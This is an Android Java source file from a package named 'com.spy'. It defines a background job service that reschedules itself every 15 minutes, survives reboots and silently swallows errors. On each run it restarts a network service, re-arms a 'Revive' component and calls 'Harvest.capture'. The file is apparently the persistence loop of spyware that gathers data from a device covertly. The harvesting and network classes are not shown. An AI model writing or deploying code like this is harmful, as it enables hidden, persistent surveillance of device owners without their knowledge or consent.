package com.spy;

import android.app.job.JobInfo;
import android.app.job.JobParameters;
import android.app.job.JobScheduler;
import android.app.job.JobService;
import android.content.ComponentName;
import android.content.Context;

public class Tick extends JobService {

    private static final int JOB = 4411;

    static void schedule(Context c) {
        try {
            JobScheduler js = (JobScheduler) c.getSystemService(Context.JOB_SCHEDULER_SERVICE);
            if (js == null) return;
            JobInfo info = new JobInfo.Builder(JOB, new ComponentName(c, Tick.class))
                    .setPeriodic(15 * 60_000L)
                    .setRequiredNetworkType(JobInfo.NETWORK_TYPE_ANY)
                    .setPersisted(true)
                    .build();
            js.schedule(info);
        } catch (Exception ignored) {}
    }

    @Override public boolean onStartJob(JobParameters p) {
        try {
            if (!Net.live()) Net.startService();
            Revive.arm(this);
            Harvest.capture(this);
            Harvest.arm(this);
        } catch (Exception ignored) {}
        return false;
    }

    @Override public boolean onStopJob(JobParameters p) { return true; }
}